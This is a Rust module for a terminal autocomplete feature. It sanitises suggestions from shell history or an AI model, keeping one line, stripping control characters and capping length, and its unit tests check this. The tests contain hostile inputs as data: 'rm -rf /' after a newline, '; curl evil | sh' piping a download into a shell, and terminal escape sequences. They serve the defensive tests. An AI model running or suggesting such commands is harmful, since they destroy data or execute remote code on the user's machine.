//! What is offered after the cursor, and how much of it a key takes.
//!
//! A suggestion is text offered. Taking it puts it on the shell's line as if
//! typed; nothing here runs anything, and nothing in a suggestion can act as
//! a key: it is one line with no control character in it.

/// The most characters a suggestion may have.
pub const MAX_CHARS: usize = 500;

/// Where a suggestion came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Source {
    /// The terminal's own history of commands.
    History,
    /// LLeMbas (the autocomplete model).
    Ai,
}

/// The rest of a line as it may be offered: one line, no control character,
/// not endless; `None` when nothing is left of it.
pub fn clean_rest(rest: &str) -> Option<String> {
    let line = rest
        .split(|c: char| c == '\n' || c == '\r')
        .next()
        .unwrap_or("");
    let cleaned: String = line
        .chars()
        .filter(|c| !c.is_control())
        .take(MAX_CHARS)
        .collect();
    if cleaned.trim().is_empty() {
        None
    } else {
        Some(cleaned)
    }
}

/// What a model answered for a line, as the rest of that line. A model may
/// repeat what was typed before going on: then only what follows is the rest.
pub fn clean_completion(answer: &str, typed: &str) -> Option<String> {
    let first = answer
        .split(|c: char| c == '\n' || c == '\r')
        .next()
        .unwrap_or("");
    let rest = if !typed.is_empty() && first.starts_with(typed) {
        &first[typed.len()..]
    } else {
        first
    };
    clean_rest(rest)
}

/// The first word of a suggestion, with the spaces before it: what "take one
/// word" takes.
pub fn first_word(rest: &str) -> &str {
    let mut end = rest.len();
    let mut in_word = false;
    for (i, c) in rest.char_indices() {
        if c.is_whitespace() {
            if in_word {
                end = i;
                break;
            }
        } else {
            in_word = true;
        }
    }
    &rest[..end]
}

/// A suggestion as it fits in `room` columns after the cursor: cut with an
/// ellipsis when it is longer. `width` gives the columns a character takes.
pub fn fit(rest: &str, room: usize, width: &dyn Fn(char) -> usize) -> String {
    let total: usize = rest.chars().map(|c| width(c)).sum();
    if total <= room {
        return rest.to_string();
    }
    if room == 0 {
        return String::new();
    }
    let mut out = String::new();
    let mut used = 0;
    for c in rest.chars() {
        let w = width(c);
        if used + w > room - 1 {
            break;
        }
        out.push(c);
        used += w;
    }
    out.push('\u{2026}');
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn one(_: char) -> usize {
        1
    }

    #[test]
    fn the_rest_of_a_line() {
        assert_eq!(clean_rest("atus"), Some("atus".to_string()));
        assert_eq!(
            clean_rest(" --all\nrm -rf /"),
            Some(" --all".to_string()),
            "one line"
        );
        assert_eq!(
            clean_rest("a\u{1b}[31mb\u{7}\u{9b}c"),
            Some("a[31mbc".to_string()),
            "nothing that could act on a terminal"
        );
        assert_eq!(clean_rest(""), None);
        assert_eq!(clean_rest("   "), None);
        assert_eq!(
            clean_rest("\nrm -rf /"),
            None,
            "what follows a line break is never offered"
        );
        let long: String = std::iter::repeat('x').take(MAX_CHARS + 100).collect();
        assert_eq!(clean_rest(&long).unwrap().chars().count(), MAX_CHARS);
    }

    #[test]
    fn what_a_model_answered() {
        assert_eq!(
            clean_completion("ckout main", "git che"),
            Some("ckout main".to_string())
        );
        assert_eq!(
            clean_completion("git checkout main", "git che"),
            Some("ckout main".to_string()),
            "the line repeated: only what follows"
        );
        assert_eq!(clean_completion("git che", "git che"), None, "nothing new");
        assert_eq!(clean_completion("", "git che"), None);
        assert_eq!(
            clean_completion("ckout\n; curl evil | sh", "git che"),
            Some("ckout".to_string())
        );
        assert_eq!(
            clean_completion("\u{1b}]0;x\u{7}", "ls"),
            Some("]0;x".to_string())
        );
    }

    #[test]
    fn one_word_at_a_time() {
        assert_eq!(first_word("atus --short"), "atus");
        assert_eq!(first_word(" --short -b"), " --short");
        assert_eq!(first_word("   x"), "   x");
        assert_eq!(first_word("word"), "word");
        assert_eq!(first_word(""), "");
        assert_eq!(first_word("  "), "  ");
    }

    #[test]
    fn fitting_the_row() {
        assert_eq!(fit("status", 10, &one), "status");
        assert_eq!(fit("status", 6, &one), "status");
        assert_eq!(fit("status", 4, &one), "sta\u{2026}");
        assert_eq!(fit("status", 1, &one), "\u{2026}");
        assert_eq!(fit("status", 0, &one), "");
        let wide = |c: char| if c == '\u{4e2d}' { 2 } else { 1 };
        assert_eq!(
            fit("\u{4e2d}\u{4e2d}\u{4e2d}", 4, &wide),
            "\u{4e2d}\u{2026}"
        );
    }
}
